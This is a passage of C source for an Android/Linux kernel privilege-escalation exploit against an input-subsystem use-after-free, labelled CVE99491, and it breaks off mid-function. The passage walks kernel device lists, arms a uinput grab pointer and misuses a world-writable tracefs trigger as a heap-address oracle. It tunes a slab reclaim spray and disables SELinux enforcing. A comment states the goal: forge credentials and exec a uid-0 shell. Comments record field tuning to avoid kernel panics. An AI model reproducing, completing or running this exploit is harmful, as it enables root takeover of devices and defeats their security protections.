     * it back on top of an uninitialized policy is the one combination that
     * bricks a running system (unknown-SID flood, init cannot set properties,
     * system_server dies).  Permissive + initialized=0 at least keeps the
     * device usable until the next reboot. */
    printf("[!] initialized still 0: leaving enforcing at 0 (reboot to recover)\n");
    return 0;
}

/*
 * The uinput trigger's input_dev sits near the tail of the static
 * input_dev_list.  Walk backwards from head.prev (the pad, registered
 * after the uinput device) and match input_id: bustype=BUS_VIRTUAL,
 * vendor=WACOM_VID, product=0x9941, version=0.  Each device read is a
 * 1600-byte guarded copy, which stays inside kmalloc-2k's usercopy
 * region (2048) and covers both input_id (24) and node (1488).
 */
#define UINPUT_ID_QWORD 0x00009941056a0006ULL

static int find_uinput_dev(struct pchain *pc, unsigned long long slide,
                           long spray_n, unsigned long long *devp) {
    unsigned char prev[16] = { 0 }, buf[4096];
    unsigned long long head = SYM_INPUT_DEV_LIST + slide;
    unsigned long long node;

    if (!is_kptr(head)) {
        PLOG("input_dev_list symbol invalid %#llx\n", head);
        return -1;
    }
    if (pchain_read_n(pc, head, prev, buf, 16, spray_n) < 0) {
        PLOG("input_dev_list head read failed\n");
        return -1;
    }
    memcpy(prev, buf, 16);
    node = ld64(buf + 8);              /* head.prev = newest device */
    /* Each run leaves uhid/input devices behind (armed holder, stale
     * pairs), so the uinput device we just created can be far down
     * input_dev_list.  Walk a much longer window before giving up. */
    for (int hop = 0; hop < 12; hop++) {
        unsigned long long dev;

        if (!is_kptr(node) || (node & 7)) {
            PLOG("input_dev_list node invalid %#llx\n", node);
            return -1;
        }
        if (node == head)
            break;
        dev = node - IDEV_NODE_OFF;
        if (pchain_read_n(pc, dev, prev, buf, 1600, spray_n) < 0) {
            PLOG("input_dev read failed hop=%d dev=%#llx\n", hop, dev);
            return -1;
        }
        memcpy(prev, buf, 16);
        PLOG("input_dev hop=%d dev=%#llx id=%04x:%04x:%04x:%04x\n", hop,
             dev, ld16(buf + IDEV_ID_OFF),
             ld16(buf + IDEV_ID_OFF + 2), ld16(buf + IDEV_ID_OFF + 4),
             ld16(buf + IDEV_ID_OFF + 6));
        if (ld64(buf + IDEV_ID_OFF) == UINPUT_ID_QWORD) {
            *devp = dev;
            printf("[+] uinput dev %#llx (list hop %d)\n", dev, hop + 1);
            PLOG("uinput dev=%#llx hop=%d\n", dev, hop + 1);
            return 0;
        }
        node = ld64(buf + IDEV_NODE_OFF + 8); /* node.prev */
    }
    return -1;
}

/*
 * Point the uinput input_dev's grab at the anchor's fake handle.  Two
 * EV_ABS stores (low/high half) are enough; both still run through the
 * pad chain, and the result is read back before the uinput trigger is
 * trusted.  No event is injected into the uinput device between the two
 * halves, so the intermediate pointer is never dereferenced.
 */

static int uchain_setup(struct pchain *pc, unsigned long long slide,
                        long spray_n) {
    unsigned long long dev = 0, h = pc->base + UHID_DATA_OFF + C_OFF_H;
    unsigned char prev[16], buf[4096];
    int i, ok = 0;

    if (find_uinput_dev(pc, slide, spray_n, &dev) < 0)
        return -1;
    for (i = 0; i < 3 && !ok; i++) {
        if (pchain_re(pc, dev + IDEV_GRAB_OFF, EV_ABS, 0,
                      (int)(unsigned)h, spray_n) < 0)
            break;
        spray_drain();
        if (pchain_re(pc, dev + IDEV_GRAB_OFF + 4, EV_ABS, 0,
                      (int)(unsigned)(h >> 32), spray_n) < 0)
            break;
        spray_drain();
        memset(prev, 0xAA, sizeof(prev));
        if (pchain_read_n(pc, dev + IDEV_GRAB_OFF, prev, buf, 64,
                          spray_n) == 0) {
            unsigned long long got = ld64(buf);

            PLOG("grab try %d got=%#llx want=%#llx\n", i + 1, got, h);
            if (got == h)
                ok = 1;
        }
    }
    if (!ok) {
        printf("[!] uinput grab setup failed; pad chain fallback\n");
        PLOG("uinput grab failed\n");
        return -1;
    }
    printf("[+] uinput trigger armed (grab=%#llx)\n", h);
    PLOG("uinput armed grab=%#llx\n", h);
    return 0;
}

/* --- tracefs cred leak (kmem_cache_alloc raw ring) ------------------- */

static int trace_wr(const char *path, const char *s) {
    int fd = open(path, O_WRONLY);
    if (fd < 0)
        return -1;
    ssize_t n = write(fd, s, strlen(s));
    close(fd);
    return n < 0 ? -1 : 0;
}

static void trace_drain_cpu(int cpu) {
    static unsigned char tmp[65536];
    char path[128];
    snprintf(path, sizeof(path), TR_PATH "/per_cpu/cpu%d/trace_pipe_raw", cpu);
    int fd = open(path, O_RDONLY | O_NONBLOCK);
    if (fd < 0)
        return;
    while (read(fd, tmp, sizeof(tmp)) > 0)
        ;
    close(fd);
}

static void trace_reset(void) {
    int fd = open(TR_PATH "/trace", O_WRONLY | O_TRUNC);
    int ncpu = cpu_count();
    if (fd >= 0)
        close(fd);
    for (int c = 0; c < ncpu; c++)
        trace_drain_cpu(c);
}

/* Fire rss_stat so the world-writable trigger enables kmem_cache_alloc. */
static void trace_kick(void) {
    size_t n = 4UL << 20;
    unsigned char *p = mmap(NULL, n, PROT_READ | PROT_WRITE,
                            MAP_PRIVATE | MAP_ANONYMOUS, -1, 0);
    if (p == MAP_FAILED)
        return;
    for (size_t i = 0; i < n; i += TR_PAGE)
        p[i] = 1;
    munmap(p, n);
}

static unsigned trace_u32(const unsigned char *b, size_t o) {
    unsigned v;
    memcpy(&v, b + o, 4);
    return v;
}
static unsigned long long trace_u64(const unsigned char *b, size_t o) {
    unsigned long long v;
    memcpy(&v, b + o, 8);
    return v;
}

static long trace_read_cpu(int cpu, unsigned char *buf, size_t cap) {
    char path[128];
    size_t tot = 0;
    snprintf(path, sizeof(path), TR_PATH "/per_cpu/cpu%d/trace_pipe_raw", cpu);
    int fd = open(path, O_RDONLY | O_NONBLOCK);
    if (fd < 0)
        return -1;
    while (tot < cap) {
        ssize_t n = read(fd, buf + tot, cap - tot);
        if (n <= 0)
            break;
        tot += (size_t)n;
    }
    close(fd);
    return (long)tot;
}

/* --- kmem tracepoint oracle probe (non-exploit) ---------------------- */

/* `input_dev` is 1592 bytes on the 117 build, so its kzalloc lands in
 * kmalloc-2k (bytes_alloc=2048).  The probe uses the world-writable
 * rss_stat trigger to enable kmalloc/kmem_cache_alloc, creates a single
 * touch UHID device, and scans the raw ring for that allocation.  It never
 * creates a pad, never triggers the UAF, and writes no RUN/PARKED marker. */
#define TRACE_PROBE_INPUT_REQ (g_prof.input_dev_size) /* 6.6: 1632 */

static int trace_probe_event_enable(int enable) {
    const char *trig = TR_PATH "/events/kmem/rss_stat/trigger";
    char *on = (char *)"enable_event:kmem:kmalloc\n";
    char *on2 = (char *)"enable_event:kmem:kmem_cache_alloc\n";
    char *on3 = (char *)"enable_event:kmem:kfree\n";
    char *off = (char *)"!enable_event:kmem:kmalloc\n";
    char *off2 = (char *)"!enable_event:kmem:kmem_cache_alloc\n";
    char *off3 = (char *)"!enable_event:kmem:kfree\n";

    trace_wr(TR_PATH "/tracing_on", "0");
    trace_reset();
    if (enable) {
        trace_wr(trig, off);
        trace_wr(trig, off2);
        trace_wr(trig, off3);
        trace_wr(trig, on);
        trace_wr(trig, on2);
        trace_wr(trig, on3);
        trace_wr(TR_PATH "/tracing_on", "0");
        trace_reset();
        trace_kick();
        usleep(50000);
        trace_wr(TR_PATH "/tracing_on", "0");
        trace_reset();
    } else {
        trace_wr(trig, off);
        trace_wr(trig, off2);
        trace_wr(trig, off3);
        trace_reset();
    }
    return 0;
}

/* --- tracefs reclaim oracle ------------------------------------------ */

struct oracle_rec {
    unsigned long long ptr;
    unsigned long long site;
    unsigned long long req;   /* bytes_req as the ring reported it */
    int cpu;
};

static int oracle_collect(const unsigned char *b, size_t n,
                          struct oracle_rec *rec, int max, int cpu) {
    int found = 0;

    for (size_t base = 0; base + TR_PAGE <= n; base += TR_PAGE) {
        unsigned long long commit = trace_u64(b, base + 8);
        size_t o = base + 16, end = base + 16 + commit;

        if (end > base + TR_PAGE)
            end = base + TR_PAGE;
        while (o + 4 <= end) {
            unsigned hdr = trace_u32(b, o), tl = hdr & 31;
            unsigned td = hdr >> 5;
            size_t total;
            int data = 0;

            if (tl == 29) {
                if (!td)
                    break;
                total = 4 + trace_u32(b, o + 4);
            } else if (tl == 30 || tl == 31) {
                total = 8;
            } else if (tl == 0) {
                total = 4 + trace_u32(b, o + 4);
                data = 1;
            } else {
                total = 4 + tl * 4;
                data = 1;
            }
            size_t p = o + (tl == 0 ? 8 : 4);
            if (data && total >= 40 && p + 40 <= end) {
                unsigned long long ptr = trace_u64(b, p + 16);
                unsigned long long req = trace_u64(b, p + 24);
                unsigned long long alloc = trace_u64(b, p + 32);

                /* REVERTED: widening this to "any kmalloc-2k request"
                 * (req >= 1024) floods the 128-entry record array with every
                 * 2k allocation on the box, so the real input_dev triple is
                 * pushed out and the same-site/minimal-span selector below
                 * finds nothing.  Measured on 6.6: 3/3 runs failed all four
                 * capture retries where unmodified HEAD captured on try 1.
                 *
                 * The exact request size is what identifies input_dev.  If
                 * another layout needs a different value it belongs in the
                 * profile (input_dev_size), not in a wider filter here. */
                if (req == TRACE_PROBE_INPUT_REQ && alloc == 2048 &&
                    found < max) {
                    rec[found].ptr = ptr;
                    rec[found].site = trace_u64(b, p + 8);
                    rec[found].cpu = cpu;
                    rec[found].req = req;
                    found++;
                }
            }
            if (total < 4)
                break;
            o += total;
        }
    }
    return found;
}

/* True if the raw ring has a kmalloc-2k record at `ptr` (allocation of
 * any request size that rounds to 2048, which covers the 1664-byte skb
 * data allocation). */
static int oracle_ptr_present(const unsigned char *b, size_t n,
                              unsigned long long ptr) {
    for (size_t base = 0; base + TR_PAGE <= n; base += TR_PAGE) {
        unsigned long long commit = trace_u64(b, base + 8);
        size_t o = base + 16, end = base + 16 + commit;

        if (end > base + TR_PAGE)
            end = base + TR_PAGE;
        while (o + 4 <= end) {
            unsigned hdr = trace_u32(b, o), tl = hdr & 31;
            unsigned td = hdr >> 5;
            size_t total;
            int data = 0;

            if (tl == 29) {
                if (!td)
                    break;
                total = 4 + trace_u32(b, o + 4);
            } else if (tl == 30 || tl == 31) {
                total = 8;
            } else if (tl == 0) {
                total = 4 + trace_u32(b, o + 4);
                data = 1;
            } else {
                total = 4 + tl * 4;
                data = 1;
            }
            size_t p = o + (tl == 0 ? 8 : 4);
            if (data && total >= 40 && p + 40 <= end &&
                trace_u64(b, p + 16) == ptr) {
                unsigned long long rq = trace_u64(b, p + 24);
                unsigned long long al = trace_u64(b, p + 32);

                /* Only the cache class matters: the request size differs by
                 * transport (UDP adds 48 B of header) and by SKB_DATA_ALIGN,
                 * so comparing it to a fixed profile constant produced
                 * "true hit reported as miss" in the field.
                 * Dump what we actually see so the next field log is
                 * self-explanatory. */
                if (al == 2048)
                    return 1;
                PLOG("oracle ptr hit but wrong class: ptr=%#llx req=%llu alloc=%llu site=%#llx\n",
                     ptr, rq, al, trace_u64(b, p + 8));
                return 0;   /* the slot exists but is not our 2k class */
            }
            if (total < 4)
                break;
            o += total;
        }
    }
    return 0;
}

static int oracle_capture_begin(void) {
    trace_probe_event_enable(1);
    if (trace_wr(TR_PATH "/tracing_on", "1") != 0)
        return -1;
    return 0;
}

/* Cheap re-arm for a capture RETRY.
 *
 * oracle_capture_begin() is the full setup: trace_probe_event_enable(1)
 * re-writes the rss_stat trigger, calls trace_kick() and sleeps 50 ms so the
 * world-writable trigger enables the kmem events.  On a retry that work is
 * already done -- the events stay enabled across attempts, only the ring is
 * dirty and tracing_on was switched off by oracle_capture_cands().
 *
 * Measured cost of the full re-arm inside the retry loop: ~155 ms per
 * attempt (973 -> 1127 -> 1280 -> 1441 ms in the +ms log fields), of which
 * trace_kick() + usleep(50000) is the bulk.  A 4-attempt run paid 554 ms for
 * capture alone.  Resetting the ring and switching tracing back on is all a
 * retry needs, so it costs ~85 ms instead.
 *
 * trace_reset() is kept: without it the next attempt reads the previous
 * attempt's records mixed with noise, which is exactly what made the
 * pre-fix retries no-ops. */
static int oracle_rearm(void) {
    trace_wr(TR_PATH "/tracing_on", "0");
    trace_reset();
    if (trace_wr(TR_PATH "/tracing_on", "1") != 0)
        return -1;
    return 0;
}

/* Reads every CPU ring once and stops the probe.
 *
 * CONTRACT: this leaves tracing_on=0 and does NOT restore it.  A caller that
 * wants another attempt must re-arm first -- oracle_rearm() for a retry
 * (events already enabled), oracle_capture_begin() for a cold start.  Skipping
 * that is what made the R32 retries no-ops (see the re-arm comment in
 * pchain_first).
 */
static int oracle_capture_cands(unsigned long long out[3], int *n_out) {
    struct oracle_rec rec[128];
    unsigned char *buf;
    int n = 0, ncpu = cpu_count();

    trace_wr(TR_PATH "/tracing_on", "0");
    buf = malloc(4 << 20);
    if (!buf)
        return -1;
    for (int c = 0; c < ncpu; c++) {
        long got = trace_read_cpu(c, buf, 4 << 20);

        if (got > 0)
            n += oracle_collect(buf, (size_t)got, rec + n,
                                128 - n, c);
    }
    free(buf);
    /* wacom allocates pen, touch, then the pad sibling; the second
     * allocation in the first three-record group is usually
     * shared->touch_input, but the close-time kfree check decides. */
    /* Pick the TIGHTEST same-site triple.
     *
     * A device creation allocates pen, touch and the pad sibling back to back,
     * so the real triple sits within a few slabs (tens of KB).  Requiring only
     * "three records share a call_site" is not enough: the ring holds events
     * from the whole boot, and cross-CPU concatenation happily produced triples
     * whose pointers were hundreds of megabytes apart (2026-12-02 19:33 field
     * run: 0x…804f23e800 / 0x…8892714000 / 0x…8924ee0000) -- those are not one
     * device, so the kfree scan then "found" a free for the wrong object and the
     * spray could never hit it.  Choosing the minimal address span fixes that,
     * and preferring triples that stay on one CPU breaks ties.
     */
    {
        int best = -1;
        unsigned long long best_span = ~0ULL;
        int best_samecpu = 0;

        for (int i = 0; i + 2 < n; i++) {
            if (rec[i].site != rec[i + 1].site ||
                rec[i].site != rec[i + 2].site)
                continue;
            {
                unsigned long long a = rec[i].ptr, b = rec[i + 1].ptr;
                unsigned long long c = rec[i + 2].ptr;
                unsigned long long lo = a, hi = a;
                unsigned long long span;
                int samecpu;

                if (b < lo) lo = b;
                if (c < lo) lo = c;
                if (b > hi) hi = b;
                if (c > hi) hi = c;
                span = hi - lo;
                /* Sibling allocations of one device never span more than a
                 * few megabytes; anything wider is a different device. */
                if (span > (8ULL << 20))
                    continue;
                samecpu = (rec[i].cpu == rec[i + 1].cpu &&
                           rec[i].cpu == rec[i + 2].cpu);
                if (span < best_span || (span == best_span && samecpu && !best_samecpu)) {
                    best = i;
                    best_span = span;
                    best_samecpu = samecpu;
                }
            }
        }
        if (best >= 0) {
            out[0] = rec[best].ptr;
            out[1] = rec[best + 1].ptr;
            out[2] = rec[best + 2].ptr;
            g_cand_cpu = rec[best + 1].cpu;
            *n_out = 3;
            PLOG("oracle candspan=%#llx samecpu=%d cand_cpu=%d req=%llu/%llu/%llu\n",
                 best_span, best_samecpu, g_cand_cpu, rec[best].req,
                 rec[best + 1].req, rec[best + 2].req);
            return 0;
        }
    }
    return -1;
}

/* One ring buffer can contain both the close-time kfree of the touch
 * sibling and the skb allocation our immediately-following sniff chunk
 * placed on it.  Walk it once: the kfree identifies the real touch
 * candidate; a matching skb allocation at that candidate means the slot
 * is already ours. */
static int oracle_free_alloc_scan(const unsigned char *b, size_t n,
                                  const unsigned long long *cand, int ncand,
                                  int *idx, int *alloc_hit) {
    int found = -1, hit = 0, npage = 0;
    int own = 0, own2k = 0, own4k = 0;

    for (size_t base = 0; base + TR_PAGE <= n; base += TR_PAGE) {
        unsigned long long commit = trace_u64(b, base + 8);
        size_t o = base + 16, end = base + 16 + commit;

        if (end > base + TR_PAGE)
            end = base + TR_PAGE;
        while (o + 4 <= end) {
            unsigned hdr = trace_u32(b, o), tl = hdr & 31;
            unsigned td = hdr >> 5;
            size_t total;
            int data = 0;

            if (tl == 29) {
                if (!td)
                    break;
                total = 4 + trace_u32(b, o + 4);
            } else if (tl == 30 || tl == 31) {
                total = 8;
            } else if (tl == 0) {
                total = 4 + trace_u32(b, o + 4);
                data = 1;
            } else {
                total = 4 + tl * 4;
                data = 1;
            }
            size_t p = o + (tl == 0 ? 8 : 4);
            if (data && total >= 24 && p + 24 <= end) {
                {
                    unsigned long long rp = trace_u64(b, p + 16);
                    for (int j = 0; j < ncand; j++) {
                        if (rp != cand[j])
                            continue;
                        g_dbg_ptr = rp;
                        g_dbg_site = trace_u64(b, p + 8);
                        g_dbg_req = total >= 32 ? trace_u64(b, p + 24) : 0;
                        g_dbg_alloc = total >= 40 ? trace_u64(b, p + 32) : 0;
                        g_dbg_kind = (total >= 40) ? 1 : 0; /* 1=alloc,0=free */
                        g_dbg_count++;
                    }
                }
                if (total < 40) {
                    unsigned long long q = trace_u64(b, p + 16);

                    for (int j = 0; j < ncand; j++)
                        if (q == cand[j]) {
                            found = j;
                            /* Whose free is it?  If the pid is not ours the
                             * object was released asynchronously (rcu/kworker)
                             * and our sniff may run before the slot is free. */
                            PLOG("freescan cand[%d] free_pid=%u free_site=%#llx\n",
                                 j, trace_u32(b, p + 4),
                                 trace_u64(b, p + 8));
                        }
                } else if (p + 40 <= end && trace_u32(b, p + 4) == (unsigned)getpid()) {
                    /* Our own allocation records: which cache did the spray
                     * actually land in?  2048 = kmalloc-2k (same class as
                     * input_dev); 4096 means the geometry overshoots and the
                     * spray can never refill a 2k slot. */
                    own++;
                    if (trace_u64(b, p + 32) == 2048)
                        own2k++;
                    else if (trace_u64(b, p + 32) == 4096)
                        own4k++;
                }
                if (found >= 0 && p + 40 <= end &&
                           trace_u64(b, p + 16) == cand[found]) {
                    unsigned long long rq = trace_u64(b, p + 24);
                    unsigned long long al = trace_u64(b, p + 32);

                    /* Class-only comparison (see oracle_ptr_present): a fixed
                     * expected request size is transport dependent and made a
                     * real hit look like a miss in the field. */
                    if (al == 2048)
                        hit = 1;
                    else
                        PLOG("oracle alloc at cand but class=%llu (req=%llu)\n",
                             al, rq);
                    /* Reachability: did ANY allocation land on the same 4K
                     * page as the candidate?  0 means the spray never even
                     * touched that slab page. */
                    if ((trace_u64(b, p + 16) >> 12) == (cand[found] >> 12))
                        npage++;
                }
            }
            if (total < 4)
                break;
            o += total;
        }
    }
    /* One line that answers "why did we miss": whether the ring even holds an
     * allocation on the candidate's page (reachability) and whether the slot
     * is already ours (hit). */
    PLOG("freescan found=%d hit=%d samepage=%d own=%d own2k=%d own4k=%d\n",
         found, hit, npage, own, own2k, own4k);
    if (found < 0)
        return -1;
    *idx = found;
    *alloc_hit = hit;
    return 0;
}

/* Read every CPU ring once: return the identified touch candidate, the
 * CPU that performed the close-time kfree, and whether the sniff spray
 * already owns the slot. */
static int oracle_free_alloc(const unsigned long long *cand, int ncand,
                             int *idx, int *cpu_out, int *alloc_hit) {
    unsigned char *buf;
    int found = -1, fcpu = -1, hit = 0, ncpu = cpu_count();

    trace_wr(TR_PATH "/tracing_on", "0");
    buf = malloc(4 << 20);
    if (!buf)
        return -1;
    for (int c = 0; c < ncpu; c++) {
        long got = trace_read_cpu(c, buf, 4 << 20);

        if (got > 0) {
            int f = -1, h = 0;

            if (oracle_free_alloc_scan(buf, (size_t)got, cand, ncand, &f,
                                       &h) == 0) {
                if (found < 0) {
                    found = f;
                    fcpu = c;
                    hit = h;
                } else if (h) {
                    hit = 1;
                }
            }
        }
    }
    free(buf);
    if (found < 0)
        return -1;
    *idx = found;
    *cpu_out = fcpu;
    *alloc_hit = hit;
    return 0;
}

static int oracle_spray_begin(void) {
    trace_probe_event_enable(1);
    return trace_wr(TR_PATH "/tracing_on", "1") == 0 ? 0 : -1;
}

/* Scan one CPU's raw ring (cpu < 0 scans all CPUs). */
static int oracle_spray_match(unsigned long long ptr, int cpu) {
    unsigned char *buf;
    int hit = 0, ncpu = cpu_count();
    int first, last;

    if (cpu >= ncpu)
        return 0;
    first = cpu >= 0 ? cpu : 0;
    last = cpu >= 0 ? cpu + 1 : ncpu;

    trace_wr(TR_PATH "/tracing_on", "0");
    buf = malloc(4 << 20);
    if (!buf)
        return 0;
    for (int c = first; c < last && !hit; c++) {
        long got = trace_read_cpu(c, buf, 4 << 20);

        if (got > 0)
            hit = oracle_ptr_present(buf, (size_t)got, ptr);
    }
    free(buf);
    return hit;
}

static void oracle_end(void) {
    trace_wr(TR_PATH "/tracing_on", "0");
    trace_probe_event_enable(0);
    trace_reset();
}

/* Leave the pad-trigger phase without a system-wide enabled kmem probe. */
static void oracle_shutdown(void) {
    trace_wr(TR_PATH "/tracing_on", "0");
    trace_probe_event_enable(0);
}

/* --- reclaim depth calibration (oracle -> workdir -> no-oracle) ------ */

#define RECLAIM_CALIB_NAME "reclaim-calib"

/*
 * The oracle measures the real number of same-CPU skbs needed to reach the
 * freed slot.  Persist it for later boots; the release and spray geometry
 * must match or the value is ignored.
 */
static int reclaim_calib_write(long depth, const char *pattern) {
    char path[256], tmp[256];
    FILE *f;

    snprintf(path, sizeof(path), "%s/%s", g_prof.ksu_workdir,
             RECLAIM_CALIB_NAME);
    snprintf(tmp, sizeof(tmp), "%s.tmp", path);
    f = fopen(tmp, "w");
    if (!f)
        return -1;
    fprintf(f, "release=%s\nspray_len=%u\nburst=%ld\nstep=%u\n"
            "pattern=%s\nsource=oracle\ntime=%ld\n",
            g_prof.release, g_prof.spray_len, depth,
            g_prof.spray_burst_step, pattern, (long)time(NULL));
    if (fclose(f) != 0)
        return -1;
    return rename(tmp, path);
}

static int reclaim_calib_load(long *depth, const char *pattern) {
    char path[256], line[256];
    char rel[128] = "", pat[32] = "";
    unsigned int len = 0;
    long burst = 0;
    FILE *f;

    snprintf(path, sizeof(path), "%s/%s", g_prof.ksu_workdir,
             RECLAIM_CALIB_NAME);
    f = fopen(path, "r");
    if (!f)
        return -1;
    while (fgets(line, sizeof(line), f)) {
        char *nl = strchr(line, '\n');

        if (nl)
            *nl = 0;
        if (!strncmp(line, "release=", 8))
            snprintf(rel, sizeof(rel), "%s", line + 8);
        else if (!strncmp(line, "spray_len=", 10))
            len = (unsigned int)strtoul(line + 10, NULL, 0);
        else if (!strncmp(line, "burst=", 6))
            burst = atol(line + 6);
        else if (!strncmp(line, "pattern=", 8))
            snprintf(pat, sizeof(pat), "%s", line + 8);
    }
    fclose(f);
    if (strcmp(rel, g_prof.release) != 0 || len != g_prof.spray_len ||
        strcmp(pat, pattern) != 0 || burst < 1 || burst > 65536)
        return -1;
    *depth = burst;
    return 0;
}

/* SLUB geometry bound.  These counters are not an address oracle: they
 * bound how many allocations may be needed to reach a freed object, not
 * whether a given slot was reached.  Read-only and best-effort. */
#define RECLAIM_SLUB_DIR "/sys/kernel/slab/kmalloc-2k"

static int read_ulong_file(const char *path, unsigned long *out) {
    char buf[64];
    FILE *f = fopen(path, "r");

    if (!f)
        return -1;
    if (!fgets(buf, sizeof(buf), f)) {
        fclose(f);
        return -1;
    }
    fclose(f);
    if (sscanf(buf, "%lu", out) != 1)
        return -1;
    return 0;
}

static int reclaim_sysfs_bound(unsigned long *bound) {
    unsigned long ops = 0, cpu_partial = 0, objects_partial = 0;
    char path[128];

    snprintf(path, sizeof(path), "%s/objs_per_slab", RECLAIM_SLUB_DIR);
    if (read_ulong_file(path, &ops) != 0)
        return -1;
    snprintf(path, sizeof(path), "%s/cpu_partial", RECLAIM_SLUB_DIR);
    (void)read_ulong_file(path, &cpu_partial);
    snprintf(path, sizeof(path), "%s/objects_partial", RECLAIM_SLUB_DIR);
    (void)read_ulong_file(path, &objects_partial);
    /* Current slab + CPU partial + partial slabs, with a 2x margin. */
    *bound = (ops + cpu_partial + objects_partial) * 2;
    PLOG("slub objs_per_slab=%lu cpu_partial=%lu objects_partial=%lu "
         "bound=%lu\n", ops, cpu_partial, objects_partial, *bound);
    return 0;
}

/* --- mode selection -------------------------------------------------- */

struct tool_opts {
    int ksu;
    int cpu;
    long spray_n;
    long spread_ms;
    const char *syms_path;
};

    /* --- exploit: forged cred -> uid-0 shell ------------------------- */
    /*
     * One anchor does everything: outq[0] is the read pointer and the
     * input_buf carries the chain objects plus the forged cred (embedded
     * at C_OFF_FAKE from the forgery step on).  The bootstrap and the
     * arming retriggers are pad-triggered and oracle-verified; once the
     * uinput trigger's grab points at the anchor handle every later
     * write is "rewrite the anchor + inject one event", with no UAF and
     * no respray.  Writes are verified before the next step:
     *   - the selinux_state clear by /sys/fs/selinux/enforce,
     *   - the task pointer by a comm marker read back with prctl(),
     *   - the cred swap by getuid()/getgid().
     * The swap record sits at cred-2: its type word lands on
     * real_cred[6..7], restored immediately afterwards by the EV_ABS
     * 4-byte store (the chain sleeps were shortened so that window is
     * about a millisecond).  The outq is disarmed and enforcing is
     * restored before exec; the process then execs /system/bin/sh in
     * place, so commit_creds() sees cred == real_cred.  A detached holder
     * records PARKED and keeps the armed descriptors alive.
     */
static int run_real_cred(struct anchor *a, unsigned long long base,
                         unsigned long long slide, const struct tool_opts *o)
{
        int ksu_mode = o->ksu;
        long spray_n = o->spray_n, spread_ms = o->spread_ms;
        int cpu = o->cpu;
        const char *syms_path = o->syms_path;
        struct pchain pa;
        unsigned char buf[4096];
        unsigned char prev[64];
        unsigned char icred[CVE99491_CRED_MAX];
        unsigned char name[32];
        unsigned long long p0 = base + UHID_OUTQ_OFF;
        unsigned long long per_cpu_off = 0;
        unsigned long long task = 0, idle = 0, fake, eff = 0;
        unsigned long long rqv, ic, sel;
        unsigned long long mark = 0x4d4b4a4cULL;
        int i, ok = 0;

        memset(&pa, 0, sizeof(pa));
        pa.a = a;
        pa.base = base;
        pa.slide = slide;
        pa.pad_fd = -1;
        signal(SIGHUP, SIG_IGN);
        signal(SIGTERM, SIG_IGN);
        signal(SIGINT, SIG_IGN);
        if (pin_cpu(cpu) != 0) {
            perror("sched_setaffinity");
            return 1;
        }
        if (spray_setup() < 0)
            return 1;
        /* Create the uinput trigger before the UAF.  Its input_dev,
         * absinfo and evdev objects are kmalloc-2k; if they were created
         * after the touch input_dev is freed they could take the dangling
         * slot and the pad report would treat them as input_dev. */
        if (uinput_trigger_open() < 0)
            PLOG("uinput pre-open failed; pad chain only\n");
        /* Bootstrap, self-cell, the input_dev_list walk, the sniff/scan
         * and the grab stores all still spend pad fires; keep headroom
         * for read retries. */
        g_fire_cap = 64;

        /* Record PARKED before the first fire: from here on this boot holds
         * slab state that a second run must not touch.  Every armed holder
         * re-marks it, so a run that dies after arming still blocks the
         * rest of the boot. */
        (void)cve99491_parked_mark_in(g_run_dir);

        /* 1. Bootstrap pinned to the target CPU: UHID_DESTROY frees the
         * touch input_dev synchronously on this CPU, so the burst lands on
         * the freed slot without cross-CPU guessing. */
        if (pchain_first(&pa, p0, EV_PWR, (unsigned)((p0 >> 16) & 0xffff),
                         (int)(p0 >> 32), spray_n, spread_ms) < 0) {
            abort_armed_and_park("bootstrap fire failed");
        }
        for (i = 0; i < 12 && !ok; i++) {
            if (pc_write(&pa, base + UHID_HEAD_OFF, 0x17,
                         (int)(p0 & 0xffffffff), spray_n) < 0)
                break;
            {
                /* Short read (n+1 bytes) instead of a full 4380-byte
                 * uhid_event: the kernel-side length is min(count,
                 * sizeof(uhid_event)) and a stale outq[0] still pointing at a
                 * kmalloc-2k input_dev makes that copy abort in hardened
                 * usercopy (kernel BUG at mm/usercopy.c:101 -- 5 same-hash
                 * COMM=tool panics).  Only buf0 is compared below, so 8 bytes
                 * are enough. */
                int orc = outq_read_n(a, buf, 8);

                PLOG("selfcell outq_read=%d buf0=%#llx\n", orc,
                     *(unsigned long long *)buf);
                if (orc != 0)
                    continue;
            }
            ok = *(unsigned long long *)buf == p0;
        }
        if (!ok) {
            PLOG("self cell mismatch got=%#llx want=%#llx (continuing)\n",
                 *(unsigned long long *)buf, p0);
            printf("[!] self cell unverified (got=%#llx want=%#llx); continuing\n",
                   *(unsigned long long *)buf, p0);
        }
        memcpy(prev, buf, sizeof(prev));
        g_spread_ms = 0;
        printf("[+] self cell %#llx\n", p0);
        PLOG("self cell installed\n");

        /* A\(DAGGER) probe: uhid->rd_data is a 4096-byte kmemdup() object whose
         * contents come straight from our UHID_CREATE2 report descriptor, so it
         * can host the forged cred.  Only a 64K-aligned rd_data lets us place
         * fake = rd_data + 0x16 so that the chain record's EV_PWR type word
         * becomes the pointer's LOW 16 bits instead of corrupting a neighbour.
         * Report the address so the 1-in-16 hunt can be measured first. */
        /* Blind address scanning is NOT safe with the guarded short read: a
         * candidate can land on cred_jar/task_struct (usersize = 0) and the
         * n+1-byte copy aborts in hardened usercopy (kernel BUG).  Measured
         * on 6.6: the base-scan variant rebooted the device.  Keep it behind
         * an explicit switch while the host-selection strategy is redesigned. */

        /* 2. Arm the uinput trigger now.  The input_dev_list walk needs
         * only the KASLR slide and our pre-created uinput device, not the
         * task, so every later read/write can run without a reclaim. */
        /* uinput creation is occasionally transient: UI_DEV_CREATE or the
         * chain handshake fails once and succeeds on the next attempt
         * (field: "uinput setup failed" runs that pass when retried).  The
         * old code degraded straight to the pad chain, whose writes land
         * far less reliably -- that is where the rare "initialized byte
         * restore failed" aborts and the window panics came from.
         * CVE99491_UINPUT_RETRY=0 restores the single-shot behaviour so the
         * two can be A/B'd with everything else held fixed. */
         /* Default ON (5 tries): a transient uinput failure used to drop us
         * onto the pad chain, whose writes land only ~27% of the time (high-N
         * probe) -- that is slow AND dangerous. */
        int tries = getenv("CVE99491_UINPUT_RETRY") &&
                            !strcmp(getenv("CVE99491_UINPUT_RETRY"), "0")
                        ? 1
                        : 5;
        int armed = 0;

        for (i = 0; i < tries && !armed; i++) {
            if (g_uin_fd < 0) {
                g_uin_fd = uinput_trigger_open();
                if (g_uin_fd < 0) {
                    usleep(20000);
                    continue;
                }
            }
            if (uchain_setup(&pa, slide, spray_n) == 0) {
                armed = 1;
                break;
            }
            close(g_uin_fd);
            g_uin_fd = -1;
            usleep(30000);
        }
        if (armed) {
            g_uchain = 1;
            if (i)
                PLOG("uinput armed after %d retr%s\n", i + 1,
                     i == 1 ? "y" : "ies");
        } else {
